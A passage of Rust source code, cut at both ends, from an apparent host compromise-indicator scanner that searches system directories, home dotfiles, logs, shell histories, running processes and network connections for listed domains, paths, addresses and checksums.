            self.by[k].iter().filter_map(move |n| {
                let start = at.checked_sub(n.from)?;
                let end = start + n.text.len();
                hay.get(start..end)?.eq_ignore_ascii_case(&n.text).then_some((n.of, start, end))
            })
        })
    }

    /// Whether `hay` can hold one, for telling quickly that a text has none of them.
    fn may_be_in(&self, hay: &[u8]) -> bool {
        self.any || self.all_in(hay).next().is_some()
    }

    /// The same of what a terminal shows of it: `grep --color` puts its colours in the middle of a name.
    fn may_be_shown(&self, hay: &[u8]) -> bool {
        self.may_be_in(hay) || hay.contains(&0x1b) && self.may_be_in(without_sequences(&String::from_utf8_lossy(hay)).as_bytes())
    }

    /// Whether what stands in front of a path is a home: ~, ~al, $HOME, systemd's %h, /root, /home/al, or one of
    /// this machine.
    fn home_in(&self, before: &str) -> bool {
        let part = |c: char| c.is_alphanumeric() || "-_.".contains(c);
        // ("$HOME"/x)
        let before = before.trim_end_matches(['"', '\'']);
        let above = before.trim_end_matches(part);
        above.ends_with('~') || above.len() < before.len() && above.ends_with("/home/") || ["$HOME", "${HOME}", "%h"].iter().any(|h| before.ends_with(h))
            || ["/root"].into_iter().chain(self.homes.iter().map(String::as_str)).any(|h| before.strip_suffix(h).is_some_and(|b| !b.ends_with(part)))
    }

    /// Which ones a line holds, each once: as it stands, and as a terminal shows it.
    fn in_line(&self, l: &str) -> Vec<&Indicator> {
        let mut found = BTreeSet::new();
        self.in_words(l, &mut found);
        if l.contains('\x1b') {
            self.in_words(&without_sequences(l), &mut found);
        }
        found.into_iter().map(|i| &self.list[i]).collect()
    }

    fn in_words(&self, l: &str, found: &mut BTreeSet<usize>) {
        let ips = if self.nets() { addresses(l) } else { Vec::new() };
        for ip in ips {
            found.extend(self.ips.get(&ip));
            found.extend(self.networks.iter().filter(|(n, _)| in_network(ip, *n)).map(|(_, of)| of));
        }
        let part = |c: char| c.is_ascii_alphanumeric() || c == '-' || c == '_';
        for (of, from, to) in self.all_in(l.as_bytes()) {
            let (Some(before), Some(after)) = (l.get(..from), l.get(to..)) else { continue };
            let starts = if self.list[of].value.starts_with('~') { self.home_in(before) } else { !before.ends_with(part) || escaped(before.as_bytes()) };
            let whole = match self.list[of].kind {
                // evil.example is in x.evil.example, not in notevil.example or evil.example.org
                Kind::Domain | Kind::Name | Kind::Path => starts && !after.starts_with(part) && !after.strip_prefix('.').is_some_and(|r| r.starts_with(|c: char| c.is_ascii_alphanumeric())),
                // without a scheme it starts with a host, and that is a whole one
                Kind::Url => starts || self.list[of].value.contains("://"),
                // (an address by its number, above)
                _ => false,
            };
            if whole {
                found.insert(of);
            }
        }
    }
}

// ------------------------------------------------------------------------------- where

/// What is looked at in the files of a place.
#[derive(Clone, Copy, Debug, PartialEq)]
enum Look {
    /// Names and checksums: programs, and what belongs to them.
    Programs,
    /// The text as well: settings, start-up entries, and what people put there themselves.
    Both,
    /// Names and text: the system's logs.
    Logs,
    /// Names and checksums, and the text of the hidden files right in it.
    Home,
    /// Names and checksums of the files right in it, and nothing below.
    Top,
}

/// The places, in their order. The homes come where /root and /home are. A directory that two places have
/// (/bin is /usr/bin on most systems) counts in the first, so what has text comes before what is around it.
const PLACES: &[(&str, Look)] = &[
    ("/usr/bin", Look::Programs), ("/usr/sbin", Look::Programs), ("/bin", Look::Programs), ("/sbin", Look::Programs),
    ("/usr/lib/systemd/system", Look::Both), ("/usr/lib/systemd/user", Look::Both), ("/usr/lib/modules", Look::Programs), ("/usr/lib", Look::Programs), ("/usr/lib64", Look::Programs), ("/lib", Look::Programs), ("/lib64", Look::Programs), ("/usr/libexec", Look::Programs), ("/usr/games", Look::Programs),
    ("/usr/local", Look::Both), ("/etc", Look::Both), ("/boot", Look::Programs), ("/var/spool/cron", Look::Both), ("/var/log", Look::Logs), ("/opt", Look::Both), ("/srv", Look::Both), ("/var/www", Look::Both),
    ("/root", Look::Home), ("/run/user", Look::Programs), ("/dev/shm", Look::Both), ("/var/tmp", Look::Both), ("/tmp", Look::Both), ("/home", Look::Programs),
    ("/usr/share", Look::Programs), ("/var/lib", Look::Programs), ("/", Look::Top),
];
/// Those where anybody can make a link; the homes are too.
const ANYBODY_S: &[&str] = &["/home", "/run/user", "/dev/shm", "/var/tmp", "/tmp"];
/// What of a home is searched for text, besides the hidden files right in it.
const HOME_TEXTS: &[&str] = &[".ssh", ".config/systemd", ".config/autostart", ".local/share/fish"];
/// What the answer calls them.
const HOMES: &str = "the homes";

/// The share of one place: so many names looked at, and so many bytes read. Every place has its own, as
/// anybody can fill some of them. (The tests fill theirs.)
const NAMES: usize = if cfg!(test) { 500 } else { 60_000 };
const BYTES: u64 = if cfg!(test) { 1 << 20 } else { 8 << 30 };
/// The two that packages fill, and nobody else, have more names than that on an ordinary desktop.
const OF_PACKAGES: &[&str] = &["/usr/lib", "/usr/share"];
/// The homes together have those of four places, and each an equal part, but never fewer names than this.
const HOME_NAMES: usize = NAMES / 30;
/// So many links are followed in a place where anybody can make them, two and a half times as many elsewhere.
const LINKS: usize = if cfg!(test) { 40 } else { 2000 };
/// The most names that are asked for on the way behind one, those of further links counted, and the longest path
/// and target on it.
const ON_THE_WAY: usize = 40;
const WAY: usize = 1024;
/// The largest file hashed: a longer one is no program, and is named as left out.
const FILE_MAX: u64 = 1 << 30;
/// The longest text read that isn't a log: a longer one is data, and is named as left out.
const TEXT_MAX: u64 = 32 << 20;
/// How much of a file is read at once. Most have no more.
const PIECE: usize = 64 << 10;
/// How much of a text is looked at in one go.
const BLOCK: usize = if cfg!(test) { 64 << 10 } else { 1 << 20 };
/// So many files are read at the same time: that is mostly waiting for the disk, not work for a processor.
const READERS: usize = 16;
/// The most finds listed.
const FINDS: usize = 2000;

/// What a search had to leave out.
#[derive(Default)]
struct Missed {
    /// Places that were cut, and where.
    cut: Vec<String>,
    /// How many files and directories couldn't be read, and the first one with the reason.
    unread: (usize, String),
    /// Texts longer than [`TEXT_MAX`].
    long: (usize, String),
    /// Links that lead out of every place where anybody can make them, and those that are too long to follow.
    links: (usize, String),
}

impl Missed {
    /// What isn't there, or has gone since it was listed, is nothing to look at.
    fn is_gone(e: &io::Error) -> bool {
        matches!(e.raw_os_error(), Some(libc::ENOENT | libc::ENOTDIR | libc::ESRCH))
    }

    /// Something that couldn't be read.
    fn unread(&mut self, what: String, e: &io::Error) {
        if !Missed::is_gone(e) {
            Missed::one(&mut self.unread, || format!("{what}: {}", crate::util::plain_io(&e.to_string())));
        }
    }

    /// One more of a kind; the first is named.
    fn one(kind: &mut (usize, String), what: impl Fn() -> String) {
        kind.0 += 1;
        if kind.0 == 1 {
            kind.1 = what();
        }
    }

    fn told(self) -> Vec<String> {
        let kinds = [
            (self.unread, "", "files and directories that couldn't be read"),
            (self.long, ": a text longer than 32 MiB outside /var/log", "texts longer than 32 MiB outside /var/log"),
            (self.links, ": a link that isn't followed", "links that aren't followed"),
        ];
        let kinds = kinds.into_iter().filter(|((n, _), ..)| *n > 0).map(|((n, first), one, many)| if n == 1 { first + one } else { format!("{n} {many} (the first: {first})") });
        self.cut.into_iter().chain(kinds).collect()
    }
}

/// A place and its share.
struct Place {
    /// What the answer calls it.
    name: &'static str,
    dir: PathBuf,
    /// The path it goes by, which can be a link to its directory, as /bin is.
    path: PathBuf,
    look: Look,
    /// Where its links may lead: anybody can make links in a home or in /tmp.
    within: Option<PathBuf>,
    names: usize,
    /// So many of them are followed.
    links: usize,
    /// The bytes it had, and those that are left.
    most: u64,
    bytes: AtomicU64,
    /// Files it had no bytes left for.
    over: AtomicUsize,
}

/// A file that has to be read.
struct Entry {
    len: u64,
    /// Its device and inode.
    id: (u64, u64),
    path: PathBuf,
    /// For its checksums, and for its text.
    sums: bool,
    text: bool,
}

/// What was looked at, by its device and inode, and whether that was for its text too.
type Seen = HashMap<(u64, u64), bool>;

/// What there still is to do with something that is come upon: whether its names and checksums weren't looked at
/// yet, and whether its `text` wasn't, if it is wanted. A directory that was only searched for a name is searched
/// again for a text, so that what is found of one indicator doesn't hang on the others.
fn still(seen: &mut Seen, m: &std::fs::Metadata, text: bool) -> (bool, bool) {
    let id = (m.dev(), m.ino());
    let had = seen.get(&id).copied();
    seen.insert(id, text || had == Some(true));
    (had.is_none(), text && had != Some(true))
}

impl Place {
    /// The place `dir`, with one of `part` equal parts of a share.
    fn new(name: &'static str, dir: PathBuf, look: Look, part: usize, within: Option<PathBuf>) -> Place {
        let most = BYTES / part as u64;
        let links = if within.is_some() { LINKS } else { 5 * LINKS / 2 };
        Place { name, path: dir.clone(), dir, look, within, names: (NAMES / part).max(HOME_NAMES), links, most, bytes: AtomicU64::new(most), over: AtomicUsize::new(0) }
    }

    /// Whether files in this directory of it are read for their text.
    fn has_texts(&self, dir: &Path) -> bool {
        match self.look {
            Look::Both | Look::Logs => true,
            Look::Home => dir == self.dir,
            Look::Programs | Look::Top => false,
        }
    }

    /// Whether this one is, of those in such a directory.
    fn is_text(&self, p: &Path) -> bool {
        let name = p.file_name().map_or(&b""[..], |n| n.as_bytes());
        // SELinux's labels and its policy name every path that a report ever had, and start nothing
        let labels = self.name == "/etc" && (name.starts_with(b"file_contexts") || name.starts_with(b"policy.")) && p.strip_prefix(&self.dir).is_ok_and(|p| p.starts_with("selinux"));
        !labels && (self.look != Look::Home || name.starts_with(b"."))
    }

    /// Take `n` bytes from its share, if it has them.
    fn spend(&self, n: u64) -> bool {
        // the method for this was renamed after Rust 1.88, and its old name is deprecated since
        let mut left = self.bytes.load(Ordering::Relaxed);
        let had = loop {
            let Some(rest) = left.checked_sub(n) else { break false };
            match self.bytes.compare_exchange_weak(left, rest, Ordering::Relaxed, Ordering::Relaxed) {
                Ok(_) => break true,
                Err(now) => left = now,
            }
        };
        if !had {
            self.over.fetch_add(1, Ordering::Relaxed);
        }
        had
    }
}

/// Every place, and the links to a home's settings that lead out of the home, with what they lead to: the home's
/// owner made them. Where a place itself is a link, as /srv and /var/log are to another disk, it is what that
/// leads to.
fn places(root: &Root, homes: &[PathBuf]) -> (Vec<Place>, Vec<(PathBuf, Option<PathBuf>)>) {
    let (mut v, mut out) = (Vec::new(), Vec::new());
    let part = homes.len().div_ceil(4).max(1);
    let of_root = behind(root, &root.p("/root"));
    for (name, look) in PLACES {
        for h in homes.iter().filter(|h| (*name == "/root" || *name == "/home") && (Some(*h) == of_root.as_ref()) == (*name == "/root")) {
            let (part, within) = if *name == "/root" { (1, None) } else { (part, Some(h.clone())) };
            for d in HOME_TEXTS {
                let p = h.join(d);
                match real(root, &p) {
                    Some(at) if within.is_none() || at.starts_with(h) => v.push(Place::new(HOMES, at, Look::Both, part, within.clone())),
                    at if p.exists() => out.push((p, at)),
                    _ => {}
                }
            }
            v.push(Place::new(HOMES, h.clone(), Look::Home, part, within));
        }
        if *name == "/" {
            v.push(Place::new("right in /", root.0.clone(), *look, 1, None));
        } else if *look != Look::Home {
            let dir = behind(root, &root.p(name)).unwrap_or_else(|| root.p(name));
            let within = ANYBODY_S.contains(name).then(|| dir.clone());
            let mut p = Place::new(name, dir, *look, 1, within);
            p.names *= if OF_PACKAGES.contains(name) { 4 } else { 1 };
            p.path = root.p(name);
            v.push(p);
        }
    }
    (v, out)
}

/// What is behind a name, the links on the way followed; not the whole system, nor what the kernel makes up.
fn real(root: &Root, p: &Path) -> Option<PathBuf> {
    in_system(root, &std::fs::canonicalize(p).ok()?)
}

/// A path without a link in it, unless it is the whole system or what the kernel makes up.
fn in_system(root: &Root, at: &Path) -> Option<PathBuf> {
    let base = std::fs::canonicalize(&root.0).ok()?;
    let part = at.strip_prefix(&base).ok()?;
    let whole = part.as_os_str().is_empty() || ["proc", "sys"].iter().any(|d| part.starts_with(d));
    (!whole).then(|| root.0.join(part))
}

/// Where `path` leads to from a directory `at` without a link in its own path. Whoever makes a link chooses how
/// long it takes to follow (40 links of 4 KB, one behind the other, are allowed), so this goes name by name, and
/// for so many ([`ON_THE_WAY`]) only: more is the error ELOOP, and so is a path that is longer than any real one
/// ([`WAY`]). A link that leads back to itself leads nowhere.
pub(super) fn follow(mut at: PathBuf, path: &Path) -> io::Result<PathBuf> {
    let names = |p: &Path| -> Vec<OsString> {
        p.components().rev().filter_map(|c| match c {
            Component::Normal(n) => Some(n.into()),
            Component::ParentDir => Some("..".into()),
            _ => None,
        }).collect()
    };
    let (mut todo, mut left, mut passed) = (names(path), ON_THE_WAY, Vec::new());
    while let Some(name) = todo.pop() {
        if name == ".." {
            at.pop();
            continue;
        }
        at.push(name);
        if left == 0 || at.as_os_str().len() > WAY {
            return Err(io::Error::from_raw_os_error(libc::ELOOP));
        }
        left -= 1;
        let to = match std::fs::read_link(&at) {
            Ok(to) if to.as_os_str().len() > WAY => return Err(io::Error::from_raw_os_error(libc::ELOOP)),
            Ok(to) => to,
            // (not a link)
            Err(e) if e.raw_os_error() == Some(libc::EINVAL) => continue,
            Err(e) => return Err(e),
        };
        if todo.is_empty() {
            if passed.contains(&at) {
                return Err(io::Error::from_raw_os_error(libc::ENOENT));
            }
            passed.push(at.clone());
        }
        if to.is_absolute() { at = "/".into() } else { at.pop(); }
        todo.extend(names(&to));
    }
    Ok(at)
}

/// [`real`], if it is a directory.
fn behind(root: &Root, p: &Path) -> Option<PathBuf> {
    real(root, p).filter(|d| d.is_dir())
}

/// The homes, as they are named on the disk: everything in /home, and the accounts' that are elsewhere. A domain's
/// directory isn't one beside those in it: it would take their files' turn, and has only one home's share.
pub(super) fn homes(root: &Root) -> Vec<PathBuf> {
    let its = super::homes_of(root);
    let domains: Vec<PathBuf> = its.domains.iter().map(|d| root.p(&d.0)).collect();
    let in_home = std::fs::read_dir(root.p("/home")).into_iter().flatten().flatten().map(|e| e.path()).filter(|p| !domains.contains(p));
    let v: BTreeSet<PathBuf> = in_home.chain(its.all.iter().chain(its.domains.iter().flat_map(|d| &d.1)).map(|h| root.p(h))).filter_map(|p| behind(root, &p)).collect();
    v.into_iter().collect()
}

// ------------------------------------------------------------------------------- reading

/// Puts what comes in pieces together to blocks of whole lines, of up to [`BLOCK`] bytes.
#[derive(Default)]
struct Blocks(Vec<u8>);

impl Blocks {
    fn add(&mut self, mut piece: &[u8], each: &mut dyn FnMut(&[u8])) {
        loop {
            let n = piece.len().min(BLOCK - self.0.len());
            self.0.extend_from_slice(&piece[..n]);
            piece = &piece[n..];
            if self.0.len() < BLOCK {
                return;
            }
            // of a line longer than a block the end is seen again with the next one, so that nothing falls
            // between the two
            let (upto, next) = self.0.iter().rposition(|c| *c == b'\n').map_or((BLOCK, BLOCK - 2 * LONGEST), |i| (i + 1, i + 1));
            each(&self.0[..upto]);
            self.0.drain(..next);
        }
    }

    fn end(self, each: &mut dyn FnMut(&[u8])) {
        if !self.0.is_empty() {
            each(&self.0);
        }
    }
}

/// The rest of a file up to `end`, without its holes: login records can have hundreds of gigabytes of them, and
/// a log that was cut while its program wrote on starts with one. One zero byte stands for each.
struct Dense {
    f: std::fs::File,
    at: u64,
    /// Where the bytes end that are known to be there.
    known: u64,
    end: u64,
}

impl Read for Dense {
    fn read(&mut self, b: &mut [u8]) -> io::Result<usize> {
        use std::os::fd::AsRawFd;
        use std::os::unix::fs::FileExt;
        if self.at >= self.end || b.is_empty() {
            return Ok(0);
        }
        if self.at >= self.known {
            // SAFETY: an open file and integers; the reads below don't use the position this sets.
            let seek = |at: u64, to: libc::c_int| unsafe { libc::lseek(self.f.as_raw_fd(), at as libc::off_t, to) };
            let from = seek(self.at, libc::SEEK_DATA);
            if from < 0 && io::Error::last_os_error().raw_os_error() == Some(libc::ENXIO) {
                return Ok(0);
            }
            // (a file system that knows of no holes says so with an error)
            let to = if from < 0 { -1 } else { seek(from as u64, libc::SEEK_HOLE) };
            let hole = from > self.at as i64;
            (self.at, self.known) = if to > from { (from as u64, to as u64) } else { (self.at, self.end) };
            if hole {
                b[0] = 0;
                return Ok(1);
            }
        }
        let n = (b.len() as u64).min(self.known.min(self.end).saturating_sub(self.at)) as usize;
        let n = self.f.read_at(&mut b[..n], self.at)?;
        self.at += n as u64;
        Ok(n)
    }
}

/// Fill `b` from `r` as far as that goes; how much it was.
fn fill(r: &mut impl Read, b: &mut [u8]) -> io::Result<usize> {
    let mut n = 0;
    while n < b.len() {
        match r.read(&mut b[n..]) {
            Ok(0) => break,
            Ok(k) => n += k,
            Err(e) if e.kind() == io::ErrorKind::Interrupted => {}
            Err(e) => return Err(e),
        }
    }
    Ok(n)
}

/// Whether the start of a file reads like text, whatever its first bytes are, and the zeros in it aside: a
/// script can start with the letters of an archive to be passed over, and a log with a hole.
fn reads_like_text(head: &[u8]) -> bool {
    let head: Vec<u8> = b"x".iter().chain(head.iter().take(LONGEST)).copied().filter(|b| *b != 0).collect();
    super::file::magic(&head) != "data"
}

/// Whether a file with this start is a program, an archive, a picture or the like, and isn't read for text.
fn no_text(head: &[u8]) -> bool {
    let start = &head[..head.len().min(LONGEST)];
    start.contains(&0) && !matches!(super::file::magic(start), "text" | "data" | "empty" | "script") && !reads_like_text(head)
}

/// What one reader found, and its room for a file.
#[derive(Default)]
struct Finds {
    matches: Vec<Match>,
    /// How many texts it read, and the searches like this one in them.
    texts: usize,
    searches: usize,
    room: Vec<u8>,
}

/// `work` on every item, by several [`READERS`].
fn side_by_side<T: Sync>(items: &[T], work: &(dyn Fn(&T, &mut Finds) + Sync)) -> Finds {
    let next = AtomicUsize::new(0);
    let run = || {
        let mut out = Finds::default();
        while let Some(i) = items.get(next.fetch_add(1, Ordering::Relaxed)) {
            work(i, &mut out);
        }
        out
    };
    std::thread::scope(|s| {
        let others: Vec<_> = (1..READERS.min(items.len())).map(|_| s.spawn(run)).collect();
        let mut all = run();
        for t in others {
            let f = t.join().unwrap_or_else(|e| std::panic::resume_unwind(e));
            all.matches.extend(f.matches);
            all.texts += f.texts;
            all.searches += f.searches;
        }
        all
    })
}

// ------------------------------------------------------------------------------- the search

/// A find; what it shows of a text has its secrets taken out before.
fn found(i: &Indicator, place: String, what: &str, level: Level) -> Match {
    Match { indicator: i.clone(), place: sanitize(&place), what: sanitize(&crate::util::ellipsize(what.trim(), 240)), level }
}

/// One of several lines, with how many there are: "3 lines, the first: LINE".
fn several(n: usize, of: &str, line: &str) -> String {
    if n > 1 { format!("{n} {of}: {line}") } else { line.to_string() }
}

/// This program and the shell, sudo or script that started it: they have the indicators on their command
/// lines.
fn above_this() -> Vec<i32> {
    let mut v = vec![std::process::id() as i32];
    while let Some(p) = v.last().and_then(crate::sys::proc::stat).map(|s| s.2).filter(|p| *p > 1 && !v.contains(p) && v.len() < 64) {
        v.push(p);
    }
    v
}

/// One text as it is looked through, block by block.
struct Lines<'s> {
    search: &'s Search<'s>,
    /// It is one of the system's logs, a history, or a history in a database's language.
    log: bool,
    history: bool,
    sql: bool,
    /// It holds passwords and nothing else, so no line of it is shown.
    passwords: bool,
    /// It holds login records, which are no lines, and this is what is said of one.
    logins: Option<String>,
    line: usize,
    searches: usize,
    /// The first line with each indicator, how many there are, and what stands in the first.
    here: BTreeMap<&'s Indicator, (usize, usize, String)>,
}

impl<'s> Lines<'s> {
    fn new(search: &'s Search<'s>, place: &Place, p: &Path) -> Lines<'s> {
        let name = p.file_name().unwrap_or_default().as_bytes();
        let history = name.windows(4).any(|w| w == b"hist") && search.homes.iter().any(|h| p.starts_with(h));
        let sql = history && [&b".mysql"[..], b".maria", b".psql", b".redis"].iter().any(|k| name.starts_with(k));
        let (log, at) = (place.look == Look::Logs, shown(search.root, p));
        let logins = match () {
            () if log && (name.starts_with(b"wtmp") || name.starts_with(b"btmp")) => Some("a login record names it: `ctrlpanel investigate timeline 90d` shows who and when, or an earlier start".into()),
            () if log && name.starts_with(b"lastlog") => Some("a login record names it: an account's last login came from there".into()),
            () => None,
        };
        Lines { search, log, history, sql, passwords: super::evidence::password_file(&at), logins, line: 0, searches: 0, here: BTreeMap::new() }
    }

    fn block(&mut self, b: &[u8]) {
        let from = self.line;
        // (in pieces that a byte can count, which a processor does many at a time)
        self.line += b.chunks(255).map(|c| usize::from(c.iter().map(|c| u8::from(*c == b'\n')).sum::<u8>())).sum::<usize>();
        if !self.search.texts.may_be_shown(b) {
            return;
        }
        let t = String::from_utf8_lossy(b);
        if !self.history {
            for (k, l) in t.lines().enumerate() {
                if self.log && logged_search(l) {
                    self.searches += 1;
                } else {
                    self.one(from + k + 1, l);
                }
            }
            return;
        }
        // (a database's console writes its spaces as \040)
        let t = if self.sql { t.replace("\\040", " ").into() } else { t };
        let lines: Vec<&str> = t.lines().collect();
        let (mut k, mut fuel) = (0, 4 * lines.len());
        while let Some(l) = lines.get(k) {
            let skip = own_search(&lines[k..], &self.search.list, &mut fuel);
            if skip > 0 {
                self.searches += 1;
                k += skip;
                continue;
            }
            k += 1;
            self.one(from + k, l);
        }
    }

    fn one(&mut self, at: usize, l: &str) {
        if self.search.texts.may_be_shown(l.as_bytes()) {
            let l = l.trim_start_matches('\0');
            for i in self.search.texts.in_line(l) {
                let what = || match &self.logins {
                    Some(what) if l.contains('\0') => what.clone(),
                    _ if self.passwords => NAMED.into(),
                    _ => told(&without_sequences(l), self.sql),
                };
                self.here.entry(i).or_insert_with(|| (at, 0, what())).1 += 1;
            }
        }
    }

    fn end(self, p: &Path, f: &mut Vec<Match>) -> usize {
        // a log names what others tried; a configuration, a history or a job is this machine's own doing
        let level = if self.log { Level::Review } else { Level::Alert };
        let file = shown(self.search.root, p);
        f.extend(self.here.into_iter().map(|(i, (at, n, l))| if self.logins.as_ref() == Some(&l) { found(i, file.clone(), &l, level) } else { found(i, format!("{file}:{at}"), &several(n, "lines, the first", &l), level) }));
        self.searches
    }
}

/// How the journal is asked: every entry in full (-a), as one with a control character in it is "[26B blob
/// data]" otherwise, which hides what it says.
const JOURNAL: &[&str] = &["journalctl", "-q", "--no-pager", "-a", "-r", "-o", "short-iso"];

/// One search: what is looked for, where, and what had to be left out.
struct Search<'a> {
    root: &'a Root,
    sums: HashMap<&'a str, &'a Indicator>,
    which: hash::Which,
    /// By the name in lower case.
    names: HashMap<String, &'a Indicator>,
    texts: Texts,
    homes: Vec<PathBuf>,
    places: Vec<Place>,
    /// The list itself, and as text.
    source: &'a [u8],
    list: String,
    /// What this program reads from and writes to: the list and the answer.
    own: HashSet<(u64, u64)>,
    /// What came of the programs that run, so that none is read twice.
    ran: HashMap<(u64, u64), Vec<&'a Indicator>>,
    missed: Mutex<Missed>,
}

impl<'a> Search<'a> {
    fn missed(&self) -> std::sync::MutexGuard<'_, Missed> {
        self.missed.lock().unwrap_or_else(|e| e.into_inner())
    }

    /// The indicators that are one of these checksums.
    fn known(&self, h: &hash::Sums) -> Vec<&'a Indicator> {
        [&h.md5, &h.sha1, &h.sha256].into_iter().filter_map(|v| self.sums.get(v.as_str()).copied()).collect()
    }

    /// The programs that run: their command lines, and the programs themselves through /proc/PID/exe, so
    /// that a deleted file is read as well.
    fn running(&self, s: &mut Sweep) -> HashMap<(u64, u64), Vec<&'a Indicator>> {
        let mine = above_this();
        let pids = crate::sys::proc::pids();
        // each program once, whoever runs it
        let mut programs: HashMap<(u64, u64), Vec<(i32, PathBuf)>> = HashMap::new();
        for pid in &pids {
            let cmd = if mine.contains(pid) { String::new() } else { crate::sys::proc::command_line(pid) };
            for i in self.texts.in_line(&cmd) {
                s.matches.push(found(i, format!("process {pid}"), &crate::report::process::shown_command(*pid, &cmd), Level::Alert));
            }
            if self.sums.is_empty() {
                continue;
            }
            let p = PathBuf::from(format!("/proc/{pid}/exe"));
            match std::fs::metadata(&p) {
                Ok(m) => programs.entry((m.dev(), m.ino())).or_default().push((*pid, p)),
                // a thread of the kernel has no program (not found)
                Err(e) => self.missed().unread(format!("the program of process {pid}"), &e),
            }
        }
        let programs: Vec<_> = programs.into_iter().collect();
        let done: Mutex<HashMap<(u64, u64), Vec<&Indicator>>> = Mutex::default();
        let read = |p: &Path| hash::sums_of(&mut hash::open_quietly(p)?, FILE_MAX, self.which, |_| Ok(()));
        let f = side_by_side(&programs, &|(id, who), f| {
            // (the first of them can have ended meanwhile)
            let mut why = None;
            match (who.iter().find_map(|(_, p)| read(p).map_err(|e| why = Some(e)).ok()), why) {
                (Some(h), _) => {
                    let v = self.known(&h);
                    for ((pid, p), i) in who.iter().flat_map(|w| v.iter().map(move |i| (w, i))) {
                        f.matches.push(found(i, format!("process {pid}"), &format!("runs {}", std::fs::read_link(p).map(|l| shown(self.root, &l)).unwrap_or_default()), Level::Alert));
                    }
                    done.lock().unwrap_or_else(|e| e.into_inner()).insert(*id, v);
                }
                (None, Some(e)) => self.missed().unread(format!("the program of process {}", who[0].0), &e),
                _ => {}
            }
        });
        s.matches.extend(f.matches);
        s.looked.push(("running programs".into(), pids.len(), String::new()));
        if self.texts.nets() {
            let socks = crate::sys::net::sockets(false);
            for c in &socks {
                for i in self.texts.in_line(&c.remote) {
                    s.matches.push(found(i, format!("connection {} {}", c.proto, c.state), &format!("{} to {} by {}", c.local, c.remote, c.process), Level::Alert));
                }
            }
            s.looked.push(("connections".into(), socks.len(), String::new()));
        }
        // what the egress monitor and its kin have noted
        let dir = "/var/lib/ctrlpanel-net";
        for f in self.root.list(dir).iter().filter(|_| !self.texts.list.is_empty()) {
            let p = format!("{dir}/{f}");
            for i in self.texts.in_line(&self.root.read_start(&p).unwrap_or_default()) {
                s.matches.push(found(i, p.clone(), "a destination the egress monitor has seen: Network › Egress says when and by what", Level::Alert));
            }
        }
        done.into_inner().unwrap_or_else(|e| e.into_inner())
    }

    /// Whether another place has what is at `p`: one that is searched for text, if that is asked, or any. The
    /// directories above a place count too, as the rest of what is in them isn't searched either.
    fn covered(&self, p: &Path, text: bool) -> bool {
        self.places.iter().filter(|x| x.look != Look::Top).any(|x| (!text || matches!(x.look, Look::Both | Look::Logs)) && (p.starts_with(&x.dir) || p.starts_with(&x.path)) || x.dir.starts_with(p))
    }

    /// What a link in a place leads to, where that has to be looked at with the place, for its `text` or for
    /// the rest: not what has a place of its own, nor the headers that a kernel's modules link to, nor a
    /// directory where nothing `below` counts. Where anybody can make links only what stays in the home or the
    /// directory is followed: whose files the others are, the link's owner has no say in. `links` counts those
    /// whose target doesn't tell; of them a place has a share, as of all that costs time.
    fn through(&self, place: &Place, link: &Path, text: bool, below: bool, links: &mut usize) -> Option<(PathBuf, std::fs::Metadata)> {
        let out = |p: &Path| place.within.as_ref().is_some_and(|w| !p.starts_with(w));
        // (of what is outside nothing is searched for this link's sake)
        let searched = |p: &Path| self.covered(p, text && !out(p));
        let to = std::fs::read_link(link).ok()?;
        // most lead to a neighbour, which its text says already; not that of one that goes up again from a name
        // (x/../y), as that can be a link too
        let dir = link.parent()?;
        let (mut near, mut rest) = (dir.to_path_buf(), to.components());
        while let Some(Component::ParentDir) = rest.clone().next() {
            rest.next();
            near.pop();
        }
        near.push(rest.as_path());
        if to.as_os_str().len() <= WAY && !rest.any(|c| c == Component::ParentDir) && searched(&near) {
            return None;
        }
        *links += 1;
        if *links > place.links {
            return None;
        }
        let missed = || Missed::one(&mut self.missed().links, || shown(self.root, link));
        let at = match follow(dir.into(), Path::new(link.file_name()?)) {
            Ok(at) => at,
            Err(e) => {
                if !Missed::is_gone(&e) {
                    missed();
                }
                return None;
            }
        };
        let at = in_system(self.root, &at).filter(|p| !p.starts_with(self.root.p("/usr/src")) && !searched(p))?;
        let m = std::fs::symlink_metadata(&at).ok().filter(|m| m.is_file() || below && m.is_dir())?;
        if out(&at) {
            missed();
            return None;
        }
        Some((at, m))
    }

    /// The files of a place that have to be read, those with nothing in them left out; None when it isn't there
    /// or another place had it. `each` sees every name. Of what is left out it is what lies deepest. A file with
    /// several names is read once, and so is a directory that two places have (`seen`).
    fn walk(&self, place: &Place, seen: &mut Seen, each: &mut dyn FnMut(&Path)) -> Option<Vec<Entry>> {
        use std::os::unix::fs::DirEntryExt;
        // the names' own length counts too: a path can have 4096 bytes
        const LENGTH: usize = 256;
        let (with_sums, with_text) = (!self.sums.is_empty() && place.look != Look::Logs, !self.texts.list.is_empty());
        // (a home's text is right in it)
        let below = match place.look { Look::Top => false, Look::Home => self.programs(), _ => true };
        let (mut out, mut n, mut held, mut links, mut had) = (Vec::new(), 0, 0, 0, false);
        let mut todo = VecDeque::from([place.dir.clone()]);
        'walk: while let Some(dir) = todo.pop_front() {
            let list = std::fs::symlink_metadata(&dir).and_then(|m| {
                // (one that leads nowhere hides nothing)
                if m.is_symlink() && dir.exists() {
                    self.missed().cut.push(format!("{}: a link that isn't followed", shown(self.root, &dir)));
                }
                let still = if m.is_dir() { still(seen, &m, with_text && place.has_texts(&dir)) } else { (false, false) };
                if still == (false, false) { Ok(None) } else { std::fs::read_dir(&dir).map(|l| Some((l, still))) }
            });
            // (a second time only for the text)
            let (list, (names, texts)) = match list {
                Ok(Some(l)) => l,
                Ok(None) => continue,
                Err(e) => {
                    self.missed().unread(shown(self.root, &dir), &e);
                    continue;
                }
            };
            had = true;
            let sums = with_sums && names;
            // in the order of their inodes, which is about that on the disk
            let mut list: Vec<_> = list.take(place.names - n + 1).collect();
            list.sort_by_key(|e| e.as_ref().map_or(0, DirEntryExt::ino));
            for e in list {
                if n >= place.names || held >= LENGTH * place.names {
                    self.missed().cut.push(format!("{}: only the first {n} names", shown(self.root, &place.dir)));
                    break 'walk;
                }
                n += 1;
                let (p, t) = match e.and_then(|e| Ok((e.path(), e.file_type()?))) {
                    Ok(x) => x,
                    Err(e) => {
                        self.missed().unread(format!("something in {}", shown(self.root, &dir)), &e);
                        continue;
                    }
                };
                held += p.as_os_str().len();
                if t.is_dir() {
                    if below {
                        todo.push_back(p);
                    }
                    continue;
                }
                if !t.is_file() && !t.is_symlink() {
                    continue;
                }
                if names {
                    each(&p);
                }
                let text = texts && place.is_text(&p);
                let (p, m) = if t.is_symlink() {
                    // (nothing is asked of what is behind it: a home's other files, for a text)
